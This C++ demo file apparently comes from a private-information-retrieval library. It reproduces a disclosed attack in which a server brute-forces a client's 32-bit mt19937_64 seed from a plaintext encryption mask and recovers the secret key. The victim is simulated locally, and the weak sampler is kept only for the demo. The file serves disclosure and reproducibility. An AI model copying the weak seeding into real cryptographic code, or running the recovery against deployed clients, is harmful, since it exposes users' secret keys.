// Recovers the 32-bit seed of the pre-ChaCha20 client RNG by brute force.
//
// The affected PirClient seeded one std::mt19937_64 from a single
// std::random_device{}() draw and used it for both the secret key and every
// encryption mask. The masks go to the server in the clear (c1 of each
// ciphertext), so a server could replay each candidate seed, recognise the
// right one from a mask, and recover the key.
//
// Current clients use an OS-seeded ChaCha20 SecureRng instead. To keep this
// historical attack reproducible without reintroducing a weak production RNG,
// the legacy samplers are copied into this demo.
//
// Build (from the repository root; HEXL is not needed, the shim is fine.
// Benchmark, not Release: the debug-print macros are undefined otherwise):
//   cmake -S rust/onionpir -B build-demo -DCMAKE_BUILD_TYPE=Benchmark -DONIONPIR_BUILD_FFI=ON
//   cmake --build build-demo --target onionpir -j
//   c++ -std=c++20 -O2 -I rust/onionpir/cpp/includes -I rust/onionpir/cpp/hexl_compat \
//       rust/onionpir/cpp/demo/seed_recovery_demo.cpp build-demo/libonionpir.a \
//       -o seed_recovery_demo
//   (Linux: add -lpthread.)
//
// Run:
//   ./seed_recovery_demo [seed] [threads]
// Without a seed argument the victim seed is drawn at random. The search
// covers all 2^32 seeds.

#include "pir.h"
#include "rlwe.h"
#include "utils.h"

#include <algorithm>
#include <atomic>
#include <chrono>
#include <cmath>
#include <cstdio>
#include <cstring>
#include <random>
#include <thread>
#include <vector>

namespace {

void legacy_sample_ternary(uint64_t *out, size_t N, uint64_t q,
                           std::mt19937_64 &rng) {
    std::uniform_int_distribution<int> dist(0, 2);
    for (size_t i = 0; i < N; i++) {
        const int v = dist(rng);
        out[i] = v == 0 ? 0 : (v == 1 ? 1 : q - 1);
    }
}

RlweSk legacy_gen_secret_key_rns(size_t N, const std::vector<uint64_t> &qs,
                                 std::mt19937_64 &rng) {
    RlweSk sk;
    sk.data.resize(N * qs.size());
    std::uniform_int_distribution<int> dist(0, 2);
    std::vector<int8_t> tern(N);
    for (size_t i = 0; i < N; i++) {
        const int v = dist(rng);
        tern[i] = static_cast<int8_t>(v == 2 ? -1 : v);
    }
    for (size_t k = 0; k < qs.size(); k++) {
        uint64_t *out = sk.data.data() + k * N;
        for (size_t i = 0; i < N; i++) {
            out[i] = tern[i] == 0 ? 0 : (tern[i] > 0 ? 1 : qs[k] - 1);
        }
        utils::ntt_fwd(out, N, qs[k]);
    }
    return sk;
}

void legacy_sample_uniform_poly(uint64_t *out, size_t N, uint64_t q,
                                std::mt19937_64 &rng) {
    const uint64_t limit = ~uint64_t{0} - ((~uint64_t{0}) % q);
    for (size_t i = 0; i < N; i++) {
        uint64_t r;
        do { r = rng(); } while (r >= limit);
        out[i] = r % q;
    }
}

struct Victim {
    uint32_t seed;
    RlweSk sk;                // the secret key, as the client holds it
    std::vector<uint64_t> a;  // the first mask the server sees
};

// One client: the key and first mask drawn from a 32-bit seeded generator,
// in PirClient's order (the key at construction, the mask at encryption).
Victim make_victim(uint32_t seed, const PirParams &params) {
    const size_t N = DBConsts::PolyDegree;
    const std::vector<uint64_t> qs = params.get_rns_mods();
    std::mt19937_64 rng(seed);
    Victim victim{seed, {}, {}};
    victim.sk = legacy_gen_secret_key_rns(N, qs, rng);
    victim.a.resize(N);
    legacy_sample_uniform_poly(victim.a.data(), N, qs[0], rng);
    return victim;
}

// True when `seed` produces the victim's first mask coefficient. The
// generator is consumed exactly as the client did: the key's ternary
// draws first, then the mask's rejection sampling.
bool first_mask_matches(uint32_t seed, const Victim &victim, size_t N,
                         uint64_t q, std::vector<uint64_t> &ternary) {
    std::mt19937_64 rng(seed);
    legacy_sample_ternary(ternary.data(), N, q, rng);
    uint64_t r;
    legacy_sample_uniform_poly(&r, 1, q, rng);
    return r == victim.a[0];
}

}  // namespace

int main(int argc, char **argv) {
    const uint32_t given_seed =
        argc > 1 ? (uint32_t)strtoul(argv[1], nullptr, 0) : 0;
    const unsigned threads =
        argc > 2 ? (unsigned)strtoul(argv[2], nullptr, 0)
                 : std::thread::hardware_concurrency();
    const uint32_t seed = given_seed ? given_seed : std::random_device{}();
    const PirParams params(1024);
    const size_t N = DBConsts::PolyDegree;
    const uint64_t q = params.get_rns_mods()[0];

    const Victim victim = make_victim(seed, params);
    printf("victim seed      0x%x (%u)\n", seed, seed);
    printf("PolyDegree       %zu, q ≈ 2^%.0f\n", N, std::log2((double)q));
    printf("threads          %u\n", threads);
    printf("search space     2^32 seeds\n\n");

    std::atomic<bool> found{false};
    std::atomic<uint64_t> scanned{0};
    std::atomic<uint32_t> recovered{0};
    const auto started = std::chrono::steady_clock::now();
    std::atomic<bool> stop_progress{false};

    std::thread progress([&] {
        while (!stop_progress.load(std::memory_order_relaxed)) {
            std::this_thread::sleep_for(std::chrono::seconds(5));
            if (stop_progress.load(std::memory_order_relaxed)) break;
            const double done = (double)scanned.load(std::memory_order_relaxed);
            const double seconds =
                std::chrono::duration<double>(std::chrono::steady_clock::now() - started)
                    .count();
            printf("  %6.2f%% after %5.0f s (%.0f M seeds/s)\n", 100.0 * done / (1ull << 32),
                   seconds, done / seconds / 1e6);
        }
    });

    std::vector<std::thread> pool;
    const uint64_t chunk = 1ull << 22;  // seeds per task
    std::atomic<uint64_t> next_chunk{0};

    for (unsigned t = 0; t < threads; t++) {
        pool.emplace_back([&] {
            std::vector<uint64_t> ternary(N);
            while (!found.load(std::memory_order_relaxed)) {
                const uint64_t task = next_chunk.fetch_add(chunk);
                if (task >= (1ull << 32)) break;
                const uint64_t end = std::min(task + chunk, 1ull << 32);
                for (uint64_t s = task; s < end; s++) {
                    if (first_mask_matches((uint32_t)s, victim, N, q, ternary)) {
                        // Full check: replay the seed and compare key and mask.
                        const Victim replay = make_victim((uint32_t)s, params);
                        if (replay.a == victim.a &&
                            replay.sk.data.size() == victim.sk.data.size() &&
                            std::memcmp(replay.sk.data.data(), victim.sk.data.data(),
                                        replay.sk.data.size() * sizeof(uint64_t)) == 0) {
                            recovered.store((uint32_t)s);
                            found.store(true);
                            break;
                        }
                    }
                }
                scanned.fetch_add(end - task, std::memory_order_relaxed);
            }
        });
    }

    for (std::thread &t : pool) t.join();
    stop_progress.store(true);
    progress.join();

    const double seconds =
        std::chrono::duration<double>(std::chrono::steady_clock::now() - started).count();
    printf("\nrecovered seed   0x%x (%u)\n", recovered.load(), recovered.load());
    printf("secret key       %s\n",
           recovered.load() == seed ? "IDENTICAL to the victim's" : "MISMATCH");
    printf("elapsed          %.0f s over %llu seeds (%.0f M seeds/s)\n", seconds,
           (unsigned long long)scanned.load(),
           (double)scanned.load() / seconds / 1e6);
    return recovered.load() == seed ? 0 : 1;
}
